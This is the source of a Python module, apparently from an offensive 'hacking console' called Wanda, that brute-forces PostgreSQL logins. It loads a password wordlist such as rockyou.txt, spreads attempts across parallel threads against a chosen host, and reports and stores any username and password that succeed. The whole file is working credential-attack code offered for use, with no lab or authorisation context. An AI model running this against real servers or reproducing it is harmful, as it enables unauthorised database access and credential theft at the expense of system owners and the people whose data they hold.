# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/cred_postgres_brute.py — NEW FILE. PostgreSQL brute via psycopg2.
import threading
import queue as _q
import time
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "cred_postgres_brute",
    "category": "creds",
    "description": "Postgres brute — psycopg2, parallel workers",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "RHOST": None,
    "RPORT": "5432",
    "USER": "postgres",
    "DATABASE": "postgres",
    "WORDLIST": "/data/data/com.termux/files/home/rockyou.txt",
    "DELAY": "0.3",
    "MAX_ATTEMPTS": "2000",
    "THREADS": "3",
    "TIMEOUT": "10",
}
REQUIRED = ["RHOST", "WORDLIST"]

_lock = threading.Lock()
_state = {"found": False, "attempts": 0, "stop": False}


def _try_one(host, port, user, database, password, timeout, findings):
    if _state["stop"]:
        return False
    try:
        import psycopg2
    except ImportError:
        return None
    try:
        conn = psycopg2.connect(
            host=host, port=int(port), user=user, password=password,
            database=database, connect_timeout=timeout,
            sslmode="prefer",
        )
        with _lock:
            found(f"Username - {user} and Password - {password} found.")
            _state["found"] = True
            if findings:
                findings.add_cred(user, password, host, service="postgres")
            _state["stop"] = True
        conn.close()
        return True
    except Exception as e:
        msg = str(e).lower()
        if "password authentication failed" in msg or "authentication failed" in msg:
            return False
        # other errors — still not auth success
        return False


def _worker(host, port, user, database, q, delay, timeout, max_attempts, findings):
    while not _state["stop"]:
        try:
            pw = q.get(timeout=2)
        except Exception:
            return
        if pw is None:
            return
        with _lock:
            if _state["attempts"] >= max_attempts:
                _state["stop"] = True
                return
            _state["attempts"] += 1
        _try_one(host, port, user, database, pw, timeout, findings)
        time.sleep(delay)
        q.task_done()


def run(options, findings=None):
    try:
        import psycopg2
    except ImportError:
        err("psycopg2 not installed — install: pip install psycopg2-binary")
        return

    host = options["RHOST"].strip()
    port = options.get("RPORT", "5432")
    user = options.get("USER", "postgres")
    database = options.get("DATABASE", "postgres")
    wl = options["WORDLIST"]
    delay = float(options.get("DELAY", "0.3"))
    max_attempts = int(options.get("MAX_ATTEMPTS", "2000"))
    threads = max(1, min(8, int(options.get("THREADS", "3"))))
    timeout = int(options.get("TIMEOUT", "10"))

    module("POSTGRES BRUTE FORCE")
    info(f"Target: {host}:{port}  |  user: {user}  |  db: {database}")

    try:
        with open(wl, "r", encoding="latin-1") as f:
            pwds = [l.strip() for l in f if l.strip()][:max_attempts]
    except Exception as e:
        err(f"wordlist error: {e}")
        return
    info(f"loaded {len(pwds)} passwords")

    _state.update({"found": False, "attempts": 0, "stop": False})
    q = _q.Queue()
    for p in pwds:
        q.put(p)
    workers = []
    for _ in range(threads):
        t = threading.Thread(
            target=_worker,
            args=(host, port, user, database, q, delay, timeout, max_attempts, findings),
            daemon=True,
        )
        t.start()
        workers.append(t)

    start = time.time()
    for t in workers:
        t.join()
    elapsed = time.time() - start

    divider()
    if _state["found"]:
        success(f"Postgres brute — cracked ({_state['attempts']} attempts, {elapsed:.1f}s)")
    else:
        info(f"Postgres brute — {_state['attempts']} attempts, no match ({elapsed:.1f}s)")
